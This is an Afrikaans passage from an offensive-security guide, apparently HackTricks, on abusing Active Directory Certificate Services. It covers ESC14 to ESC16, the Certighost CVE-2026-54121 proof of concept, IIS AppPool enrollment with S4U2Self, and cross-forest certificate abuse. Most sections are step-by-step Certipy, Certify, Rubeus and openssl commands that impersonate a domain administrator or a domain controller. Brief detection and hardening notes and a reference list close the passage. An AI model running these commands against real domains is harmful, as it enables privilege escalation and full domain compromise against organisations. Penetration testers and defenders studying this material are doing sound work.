 **Voorvereiste**: Die aanvaller het skryftoestemmings vir die teikenrekening se `altSecurityIdentities`-kenmerk, of die toestemming om dit toe te ken in die vorm van een van die volgende toestemmings op die teiken-AD-objek:  
- Skryfeienskappe `altSecurityIdentities`  
- Skryfeienskappe `Public-Information`  
- Skryfeienskappe (alle)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Eienaar*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Scenario B: Teiken het ’n swak kartering via X509RFC822 (e-pos)

- **Historiese/voorwaardelike voorvereiste**: Die teiken het ’n swak X509RFC822-kartering in `altSecurityIdentities`, die aanvaller kan ’n inskrywer se `mail`-kenmerk wysig, en ’n geskikte sjabloon sluit daardie e-posadres in ’n kliëntstawingsertifikaat in, sonder ’n botsende SID-binding. Stawing vereis ook ’n omgewing wat steeds die swak kartering aanvaar; Volle Afdwinging verwerp sertifikaatkarterings wat slegs swak karterings gebruik. ’n Skryfbare `mail`-kenmerk alleen is bloot ’n leidraad.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Scenario C: Teiken het ’n X509IssuerSubject-kartering

- **Voorvereiste**: Die teiken het ’n swak eksplisiete X509IssuerSubject-kartering in `altSecurityIdentities`. Die aanvaller kan die `cn`- of `dNSHostName`-kenmerk op ’n slagofferhoofentiteit stel om met die onderwerp van die teiken se X509IssuerSubject-kartering ooreen te stem. Daarna kan die aanvaller ’n sertifikaat as die slagoffer inskryf en dié sertifikaat gebruik om as die teiken te staaf.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Scenario D: Teiken het ’n X509SubjectOnly-kartering

- **Voorvereiste**: Die teiken het ’n swak X509SubjectOnly-eksplisiete kartering in `altSecurityIdentities`. Die aanvaller kan die `cn`- of `dNSHostName`-kenmerk op ’n slagofferprinsipaal instel om met die onderwerp van die teiken se X509SubjectOnly-kartering ooreen te stem. Dan kan die aanvaller ’n sertifikaat as die slagoffer aanvra en dit gebruik om as die teiken te staaf.
### <span class="translation-source-anchor" id="concrete-operations"></span>konkrete bewerkings
#### Scenario A

Versoek ’n sertifikaat volgens die sertifikaatsjabloon `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Stoor en skakel die sertifikaat om

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Staaf (met die sertifikaat)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Maak skoon (opsioneel)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Vir meer spesifieke aanvalmetodes in verskeie aanvalscenario’s, verwys asseblief na die volgende: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu-toepassingsbeleide (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Verduideliking

Die [oorspronklike ESC15-navorsing](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) verduidelik hoe toepassingsbeleide wat in ’n versoek vir ’n V1-sjabloon verskaf word, die ingestelde uitgebreide sleutelgebruik op ’n **ongeïnstalleerde uitreikende CA** kan oorheers.<sup>[[15]](#references)</sup> ’n Kandidaat benodig ook ’n gepubliseerde sjabloon waarvoor inskrywing toegelaat word, wat die vereiste onderwerp-/versoekeienskappe toelaat en geen blokkerende goedkeuring- of handtekeningvereiste het nie. Inskrywingsregte alleen bewys nie dat uitbuiting moontlik is nie. Die gebruik van ’n sertifikaatversoekagent kan ook afhang van ’n geskikte tweede sjabloon en beperkings vir inskrywingsagente; bevestig die CA se pleisterstatus en die uitreikingsresultaat voordat jy beweer dat dié metode werk.

### <span class="translation-source-anchor" id="abuse-7"></span>Misbruik

Die [Certipy-dokumentasie oor voorregte-eskalasie](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) bevat meer gedetailleerde gebruiksvoorbeelde.<sup>[[14]](#references)</sup>


Certipy se `find`-opdrag kan help om V1-sjablone te identifiseer wat moontlik vatbaar is vir ESC15 as die CA nie bygewerk is nie.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Scenario A: Direkte nabootsing via Schannel

**Stap 1: Versoek ’n sertifikaat en voeg die toepassingsbeleid “Client Authentication” en die teiken-UPN in.** Die aanvaller `attacker@corp.local` teiken `administrator@corp.local` met die V1-sjabloon “WebServer” (wat die inskrywer toelaat om die onderwerp te verskaf).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Die kwesbare V1-sjabloon met “Inskrywer verskaf onderwerp”.
- `-application-policies 'Client Authentication'`: Voeg die OID `1.3.6.1.5.5.7.3.2` by die toepassingsbeleide-uitbreiding van die CSR.
- `-upn 'administrator@corp.local'`: Stel die UPN in die SAN vir nabootsing.

**Stap 2: Staaf via Schannel (LDAPS) met die verkrygde sertifikaat.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Scenario B: PKINIT/Kerberos-nabootsing via misbruik van Enrollment Agent

**Stap 1: Versoek ’n sertifikaat vanaf ’n V1-sjabloon (met “Enrollee supplies subject”), en voeg die “Certificate Request Agent”-toepassingsbeleid in.** Hierdie sertifikaat is vir die aanvaller (`attacker@corp.local`) om ’n registrasie-agent te word. Geen UPN word hier vir die aanvaller se eie identiteit gespesifiseer nie, aangesien die doel die agentvermoë is.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Voeg OID `1.3.6.1.4.1.311.20.2.1` in.

**Stap 2: Gebruik die “agent”-sertifikaat om namens ’n bevoorregte teikengebruiker ’n sertifikaat aan te vra.** Dit is ’n stap soortgelyk aan ESC3, waar die sertifikaat van Stap 1 as die agentsertifikaat gebruik word.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Stap 3: Staaf as die bevoorregte gebruiker met die “namens”-sertifikaat.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Sekuriteitsuitbreiding op die CA gedeaktiveer (globaal) – ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Verduideliking

**ESC16 (Eskalering van voorregte weens ontbrekende szOID_NTDS_CA_SECURITY_EXT-uitbreiding)** beskryf die onderdrukking van die **szOID_NTDS_CA_SECURITY_EXT** -SID-uitbreiding op CA-vlak. Dit is ’n konfigurasie-aanwyser, nie bewys dat ’n sertifikaat as ’n ander rekening kan staaf nie. Nabootsing vereis ook beheer oor die betrokke rekeningkenmerke of kartering, ’n inskryfbare kliëntstawingsjabloon en ’n sertifikaatkarteringspad wat deur die werklike domeinbeheerder of diens aanvaar word. ’n KDC met die nuutste pleisters, in Full Enforcement-modus, verwerp sertifikate sonder ’n SID-uitbreiding, tensy hulle ’n ander sterk kartering het; die UPN-slegs-Kerberos-prosedure hieronder is van toepassing op ouer KDC’s of KDC’s in versoenbaarheidsmodus wat steeds swak kartering aanvaar. Sien [Microsoft se riglyne vir sertifikaatkartering en afdwinging](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Jy kan ook na hierdie artikel verwys om meer oor die besonderhede van die beginsel te wete te kom:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Misbruik

Die volgende historiese voorbeeld van Kerberos met slegs UPN is gebaseer op [Certipy se ESC16-dokumentasie](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Dit vereis ’n KDC wat steeds die gevolglike swak kartering aanvaar; `StrongCertificateBindingEnforcement=1` is nie meer ’n ondersteunde omseiling ná die Windows-sekuriteitsopdatering van 9 September 2025 nie.<sup>[[14]](#references)</sup>

Om vas te stel of die Active Directory Certificate Services (AD CS)-omgewing kwesbaar is vir **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Stap 1: Lees die slagofferrekening se aanvanklike UPN (opsioneel – vir herstel).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Stap 2: Werk die slagofferrekening se UPN by na die teikenadministrateur se `sAMAccountName`.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Stap 3: (Indien nodig) Verkry aanmeldbewyse vir die “slagoffer”-rekening (bv. via Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Stap 4: Versoek as die “slagoffer”-gebruiker ’n sertifikaat vanaf ’n kliëntstawingsjabloon waarop die rekening kan inskryf (bv. “User”) op die ESC16-gekonfigureerde CA.** Die CA laat die SID-sekuriteitsuitbreiding uit die uitgereikte sertifikaat weg, maar dit alleen stel nie ’n bruikbare stawingskartering vas nie. Stel die omgewingsveranderlike vir die Kerberos-bewyskas (shell-opdrag):

```bash
export KRB5CCNAME=victim.ccache
```

Versoek dan die sertifikaat:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Stap 5: Stel die “slagoffer”-rekening se UPN terug.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Stap 6: Meld aan as die teikenadministrateur op ’n ouer of versoenbaarheidsmodus-KDC wat hierdie swak kartering aanvaar.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Identiteitsvervanging via Rogue LDAP/LSA-naspoor-terugbel (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Verduideliking

**Certighost** misbruik ’n **AD CS-inskrywingsnaspoor-/terugbelskakel** waar die sertifikaatowerheid (CA) vertrou op versoeker-verskafde versoekkenmerke om vas te stel watter identiteit in die uitgereikte sertifikaat geplaas moet word. In die openbare PoC sluit die vervaardigde versoek die volgende in:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: aanvallerbeheerde gasheer/IP-adres waarmee die CA kontak sal maak
- **`rmd`**: die **DNS-naam van die teikendomeinbeheerder** om na te boots

As die CA daardie nasporing volg, sal dit oor **SMB/LSA (`445`)** en **LDAP (`389`)** aan die aanvaller koppel. Die aanvaller gebruik ’n **egte masjienrekening** (gewoonlik geskep via die verstekwaarde **`ms-DS-MachineAccountQuota`**) sodat die terugbelsessie as ’n geldige domeinhoofdeelnemer staaf, maar die kwaadwillige dienste gee die **teiken-DC se** identiteitskenmerke terug:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

As die CA **nie die teruggestuurde identiteit kriptografies aan die geverifieerde terugbelhoofdeelnemer bind nie**, kan dit ’n sertifikaat vir die **domeinbeheerder** uitreik, hoewel die sessie as die aanvallerbeheerde masjienrekening geverifieer is. Dit maak die fout konseptueel anders as **Certifried**: in plaas daarvan om AD-kenmerke soos `dNSHostName` te herskryf, **vervang die aanvaller identiteitsdata tydens die CA-terugbelresolusie**.<sup>[[2]](#references)</sup>

**Nuttige voorvereistes:**

- Domeinaanmeldbewyse met **lae voorregte**
- Vermoë om ’n rekenaarrekening **te skep of te hergebruik**
- Netwerkbereikbaarheid vanaf die **CA** na aanvallerbeheerde **poorte `389` en `445`**
- Kwesbare / nie-bygewerkte CA-versoekpad (die Microsoft-opdatering van **14 Julie 2026** het **DC-validering vir `cdc`** plus ’n **vergelyking van die opgeloste SID** bygevoeg)

Die gevolglike **`.pfx`** kan dan vir **PKINIT** gebruik word, wat ’n **`.ccache`** oplewer en, in die gepubliseerde PoC-vloei, die **NT-hash van die teiken-DC**, wat gewoonlik genoeg is vir **volle domeinkompromittering**.

### <span class="translation-source-anchor" id="abuse-9"></span>Misbruik

Die openbare PoC outomatiseer die volledige ketting:<sup>[[1]](#references)</sup>

1. Skep of hergebruik ’n aanvallerbeheerde **masjienrekening**.
2. Begin **kwaadwillige LDAP- en SMB/LSA-luisteraars** op `389` en `445`.
3. Dien ’n sertifikaatversoek in wat aanvallerbeheerde **`cdc`** - en teiken-**`rmd`** -kenmerke bevat.
4. Laat die CA by die skelm luisterdienste aanmeld as die beheerde masjienrekening, maar beantwoord die identiteitsnavrae met die **teiken-DC** -kenmerke.
5. Ontvang ’n CA-ondertekende **DC-sertifikaat** en gebruik dit dan vir **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Nuttige looptydvlae vanaf die PoC:

- `--listener <ip>`: kies uitdruklik die terugroep-IP-adres wat in `cdc` geadverteer word
- `--computer-name <NAME$>`: hergebruik ’n bestaande masjienrekening in plaas daarvan om ’n nuwe een te skep

**Operasionele aantekeninge:**

- Die PoC benodig **wortelregte** , omdat dit aan **bevoorregte poorte** `389` en `445` bind.
- Suksesvolle uitbuiting skryf plaaslik ’n **DC-`.pfx`** - en **Kerberos-`.ccache`** -lêer.
- Omdat die sertifikaat aan ’n **Domeinbeheerder-rekening** gekoppel is, kan daaropvolgende aksies **sertifikaatgebaseerde Kerberos-verifikasie**, **DCSync** en hergebruik van die herwonne **masjien-NT-hash** insluit.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS-toepassingspoelmasjienregistrasie by Administrator op dieselfde gasheer

’n IIS-poel wat as `ApplicationPoolIdentity` loop, gebruik sy gasheer se **rekenaarrekening** vir uitgaande toegang tot netwerkhulpbronne. Daarom bly kode-uitvoering as `IIS AppPool\<POOL>` laagbevoorreg in die plaaslike teken, maar kan dit ’n AD CS-versoek indien wat die CA as `HOST$` verifieer; dit is ’n uitgaande identiteitoorgang, nie teken-nabootsing of ’n plaaslike verhoging van voorregte in Potato-styl nie.<sup>[[19]](#references)[[20]](#references)</sup>

Hierdie ketting vereis ’n domeingekoppelde IIS-gasheer, ’n Enterprise CA wat via RPC bereikbaar is, ’n gepubliseerde masjienverifikasiesjabloon waarvoor die rekenaar registrasieregte het, PKINIT-ondersteuning en bereikbaarheid van die KDC/SMB. ’n Pasgemaakte poelidentiteit verander die uitgaande hoofentiteit; bevestig dus dat die poel werklik `ApplicationPoolIdentity` gebruik voordat jy `HOST$` aanvaar.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Registrasie met ’n aanvallerbeheerde sleutel

Genereer die sleutelpaar en CSR weg van die IIS-bediener en hou die private sleutel. Dien **slegs die CSR** vanaf die gekompromitteerde werker in. Die [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) skep ’n instansie van `CertificateAuthority.Request`, stel `CertificateTemplate:Machine` in, roep `ICertRequest::Submit` aan en stuur die uitgereikte sertifikaat terug. Gebruik die CA-konfigurasiery `CAHOST\CA-NAME`; ’n gewone `Machine`-sjabloon bou die onderwerp vanuit AD, dus is onderwerp-/SAN-data wat deur die aanvrager verskaf word, nie nodig nie.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Kombineer die teruggestuurde sertifikaat met die **ooreenstemmende behoue sleutel**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` werk slegs wanneer Windows die sertifikaat reeds aan ’n toeganklike private sleutel kan koppel; skep PKCS#12 uitdruklik vir afsonderlike PEM-lêers:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Gebruik die PFX vir PKINIT en hou die teruggestuurde rekenaar-TGT as base64, eerder as om dit onmiddellik in te spuit:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self plus diensvervanging op dieselfde gasheer

S4U2Self stel ’n diens in staat om ’n kaartjie **aan homself** te bekom wat ’n ander gebruiker se magtigingsdata bevat. Met die rekenaar-TGT kan Rubeus daardie kaartjie vir ’n bevoorregte gebruiker aanvra, die diensnaam in die teruggestuurde KRB-CRED na CIFS herskryf en dit inspuit. Dit is die plaaslike “delegeer aan jouself”-primitief: dit vereis nie S4U2Proxy of ’n `msDS-AllowedToDelegateTo`-inskrywing nie.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Die vervangde kaartjie is slegs bruikbaar deur dienste op dieselfde **rekenaarrekening/sleutel** (hier, CIFS op `HOST`). Dit is nie ’n herbruikbare Administrateur-kaartjie vir ander domeinrekenaars nie. Die gedemonstreerde resultaat is ook bevoorregte SMB-/lêerstelseltoegang as Administrateur; om ’n plaaslike `NT AUTHORITY\SYSTEM`-proses te verkry, is steeds ’n afsonderlike stap vir afstanduitvoering nodig.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Opsporing en beveiliging

- Op die CA, korreleer Certification Services-gebeurtenisse **4886** (versoek ontvang) en **4887** (uitgereik) vir onverwagte versoeke met die `Machine`-sjabloon deur IIS-bedienerrekeninge.<sup>[[19]](#references)[[24]](#references)</sup>
- Op DC’s bevat gebeurtenis **4768** sertifikaatvelde wanneer sertifikaatvoorafverifikasie gebruik word; stel waarskuwings op vir ongewone PKINIT-TGT-versoeke vir webbedienerrekeninge. Volg op met **4769** -versoeke waarby ’n bevoorregte nagebootste identiteit en dieselfde gasheer betrokke is. Omdat Rubeus se `/altservice` die KRB-CRED-diensnaam aan die kliëntkant herskryf, moet die DC-kant se 4769-diensnaam nie noodwendig `cifs` wees nie.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Soek na `w3wp.exe` wat CA-RPC-eindpunte bereik, onverwagte ASPX-skepping, Kerberos-gewaarmerkte toegang tot administratiewe delings en aktiwiteit wat geheime uitdump. Beperk waar moontlik toegang vanaf die toepassingslaag tot CA-RPC/KDC/SMB en verwyder rekenaarinskrywingsregte of masjienverifikasiesjablone wat nie operasioneel nodig is nie.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Boskompromittering met sertifikate, in lydende vorm verduidelik

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Vertrouensverhoudings tussen woude verbreek deur gekompromitteerde CA’s

Die opstelling vir **inskrywing oor woude heen** word relatief eenvoudig gemaak. Die **wortel-CA-sertifikaat** van die hulpbronwoud word deur administrateurs **na die rekeningwoude gepubliseer** , en die **ondernemings-CA** -sertifikate van die hulpbronwoud word **by die `NTAuthCertificates`- en AIA-houers in elke rekeningwoud gevoeg**. Ter verduideliking: hierdie reëling gee die **CA in die hulpbronwoud volledige beheer** oor alle ander woude waarvoor dit PKI bestuur. Indien aanvallers hierdie CA **kompromitteer**, kan sertifikate vir alle gebruikers in sowel die hulpbron- as rekeningwoude deur hulle **vervals word**, en sodoende word die veiligheidsgrens van die woud verbreek.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Inskrywingsregte aan buitelandse sekuriteitsbeginsels toegeken

In omgewings met verskeie woude is versigtigheid nodig met betrekking tot ondernemings-CA’s wat sertifikaatsjablone **publiseer** wat **Authenticated Users of buitelandse sekuriteitsbeginsels** (gebruikers/groepe buite die woud waaraan die ondernemings-CA behoort) **inskrywings- en wysigingsregte** toestaan.\
Wanneer ’n gebruiker oor ’n vertrouensverhouding heen geverifieer word, voeg AD die **Authenticated Users-SID** by die gebruiker se token. As ’n domein dus ’n ondernemings-CA het met ’n sjabloon wat **Authenticated Users-inskrywingsregte toestaan**, kan ’n gebruiker uit ’n ander woud moontlik **vir die sjabloon inskryf**. Net so word ’n **toegangsbeheer-verhouding tussen woude geskep** as ’n sjabloon **uitdruklik inskrywingsregte aan ’n buitelandse sekuriteitsbeginsel toestaan**, wat ’n sekuriteitsbeginsel uit een woud in staat stel om **vir ’n sjabloon uit ’n ander woud in te skryf**.

Albei scenario's lei tot 'n **toename in die aanvaloppervlak** van een woud na 'n ander. 'n Aanvaller kan die instellings van die sertifikaatsjabloon uitbuit om bykomende voorregte in 'n vreemde domein te verkry.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [aniqfakhrul/CVE-2026-54121 PoC-bewaarplek](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost-tegniese ontleding](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps-blog](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Misbruik van Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, BloodHound GUI, nuwe verifikasiemetodes en versoekmetodes, en meer](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: Misbruik van Key Trust-rekeningkartering om 'n rekening oor te neem](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Die verhaal van Enhanced Key-(mis)Usage](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Relay na AD Certificate Services oor RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: Shelltoegang tot ADCS CA met YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13-misbruiktegniek](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14-misbruiktegniek](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – Voorregte-eskalasie (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Nie sommer nog 'n AD CS ESC nie](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Verkeerde konfigurasie en uitbuiting](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Heroorweging van “Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS-registrasie-PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Voorregte-eskalasie vanaf IIS AppPool via die AD CS RPC-eindpunt](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Toepassingspoel-identiteite](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft Oop Spesifikasies – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12-opdrag](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Ouditsertifiseringsdienste](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Gebeurtenis 4768: ’n Kerberos-verifikasieskaartjie is aangevra](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Gebeurtenis 4769: ’n Kerberos-dienskaartjie is aangevra](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – PowerShell-ontginningsgereedskapstel vir AD CS](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
